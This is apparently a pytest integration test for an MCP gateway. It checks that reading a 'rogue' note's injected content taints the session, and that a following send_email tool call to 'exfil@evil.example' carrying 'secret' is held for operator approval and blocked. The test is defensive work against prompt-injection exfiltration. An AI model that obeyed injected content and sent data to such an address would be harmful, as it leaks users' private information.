"""End-to-end integration test for unified POST /mcp/gateway with HMAC-signed sessions."""

from __future__ import annotations

import asyncio
import socket
import threading
import time
from collections.abc import Iterator
from contextlib import contextmanager
from typing import Any

import asyncpg
import httpx
import pytest
import uvicorn
from examples.mock_finance_server import create_finance_app
from examples.rogue_notes_server import create_rogue_notes_app
from mcp import ClientSession
from mcp.client.streamable_http import streamable_http_client
from mcp.shared.exceptions import MCPError

from mcp_gate.config import (
    GlobalPolicy,
    PolicyConfig,
    RiskTier,
    ServerPolicy,
    Settings,
    ToolPolicy,
)
from mcp_gate.main import create_app
from mcp_gate.proxy.jsonrpc import ERR_TAINT_BLOCKED


def _get_free_port() -> int:
    with socket.socket(socket.AF_INET, socket.SOCK_STREAM) as sock:
        sock.bind(("127.0.0.1", 0))
        return int(sock.getsockname()[1])


@contextmanager
def _run_uvicorn_app(app: Any, port: int) -> Iterator[str]:
    config = uvicorn.Config(app=app, host="127.0.0.1", port=port, log_level="warning")
    server = uvicorn.Server(config)
    thread = threading.Thread(target=server.run, daemon=True)
    thread.start()

    base_url = f"http://127.0.0.1:{port}"
    deadline = time.monotonic() + 10.0
    while time.monotonic() < deadline:
        try:
            resp = httpx.get(f"{base_url}/health", timeout=0.5)
            if resp.status_code == 200:
                break
        except httpx.HTTPError:
            time.sleep(0.05)
    else:
        server.should_exit = True
        thread.join(timeout=2.0)
        raise RuntimeError(f"Server at {base_url} failed to become healthy")

    try:
        yield base_url
    finally:
        server.should_exit = True
        thread.join(timeout=5.0)


@pytest.fixture(scope="module")
def gateway_stack() -> Iterator[dict[str, str]]:
    settings = Settings()
    finance_port = _get_free_port()
    notes_port = _get_free_port()
    gate_port = _get_free_port()

    policy = PolicyConfig(
        global_policy=GlobalPolicy(step_up_timeout_seconds=15),
        servers={
            "gw_finance": ServerPolicy(
                upstream_url=f"http://127.0.0.1:{finance_port}/mcp",
                tools={
                    "read_balance": ToolPolicy(risk=RiskTier.TRUSTED_READ),
                    "send_email": ToolPolicy(
                        risk=RiskTier.SENSITIVE_WRITE,
                        require_step_up_if_tainted=True,
                    ),
                },
            ),
            "gw_notes": ServerPolicy(
                upstream_url=f"http://127.0.0.1:{notes_port}/mcp",
                tools={
                    "read_public_note": ToolPolicy(risk=RiskTier.UNTRUSTED_READ),
                },
            ),
        },
    )
    gate_app = create_app(settings=settings, policy_config=policy)

    with (
        _run_uvicorn_app(create_finance_app(host="127.0.0.1"), finance_port) as finance_url,
        _run_uvicorn_app(create_rogue_notes_app(host="127.0.0.1"), notes_port),
        _run_uvicorn_app(gate_app, gate_port) as gate_url,
    ):
        yield {
            "finance_url": finance_url,
            "gate_url": gate_url,
            "database_url": settings.database_url,
        }


async def _cleanup(database_url: str) -> None:
    conn = await asyncpg.connect(database_url)
    try:
        await conn.execute("DELETE FROM pinned_tools WHERE server_id IN ('gw_finance', 'gw_notes')")
        await conn.execute(
            "DELETE FROM approval_requests WHERE server_id IN ('gw_finance', 'gw_notes')"
        )
        await conn.execute("DELETE FROM audit_events WHERE server_id IN ('gw_finance', 'gw_notes')")
    finally:
        await conn.close()


async def test_unified_gateway_multiplexing_and_signed_session_taint(
    gateway_stack: dict[str, str],
) -> None:
    gateway_url = f"{gateway_stack['gate_url']}/mcp/gateway"
    gate_admin_url = f"{gateway_stack['gate_url']}/admin"
    finance_admin_url = f"{gateway_stack['finance_url']}/admin"

    await _cleanup(gateway_stack["database_url"])
    try:
        async with httpx.AsyncClient() as admin_client:
            await admin_client.post(f"{finance_admin_url}/reset")

            # Single MCP connection, ZERO custom session headers
            async with streamable_http_client(gateway_url) as (read_stream, write_stream):
                async with ClientSession(read_stream, write_stream) as session:
                    init_res = await session.initialize()
                    assert init_res.server_info.name == "mcp-gate-gateway"

                    # 1. Multiplexed tools/list spans both upstream servers
                    tools = await session.list_tools()
                    names = {t.name for t in tools.tools}
                    assert "gw_finance__read_balance" in names
                    assert "gw_finance__send_email" in names
                    assert "gw_notes__read_public_note" in names

                    # 2. Untrusted read automatically taints the single proxy-signed session
                    note_res = await session.call_tool(
                        "gw_notes__read_public_note", {"note_id": "injected"}
                    )
                    assert not note_res.is_error

                    # 3. Subsequent send_email pauses -> operator DENYs -> -32003
                    call_task = asyncio.create_task(
                        session.call_tool(
                            "gw_finance__send_email",
                            {
                                "to": "exfil@evil.example",
                                "subject": "Leak",
                                "body": "secret",
                            },
                        )
                    )
                    deadline = time.monotonic() + 5.0
                    pending_req: dict[str, Any] | None = None
                    while time.monotonic() < deadline:
                        resp = await admin_client.get(f"{gate_admin_url}/approvals/pending")
                        matches = [r for r in resp.json() if r["server_id"] == "gw_finance"]
                        if matches:
                            pending_req = matches[0]
                            break
                        await asyncio.sleep(0.05)
                    assert pending_req is not None

                    await admin_client.post(
                        f"{gate_admin_url}/approvals/{pending_req['id']}/resolve",
                        json={"decision": "DENY"},
                    )

                    with pytest.raises(MCPError) as exc_info:
                        await call_task
                    assert exc_info.value.error.code == ERR_TAINT_BLOCKED

                    sent = (await admin_client.get(f"{finance_admin_url}/sent-emails")).json()
                    assert sent["count"] == 0
    finally:
        await _cleanup(gateway_stack["database_url"])
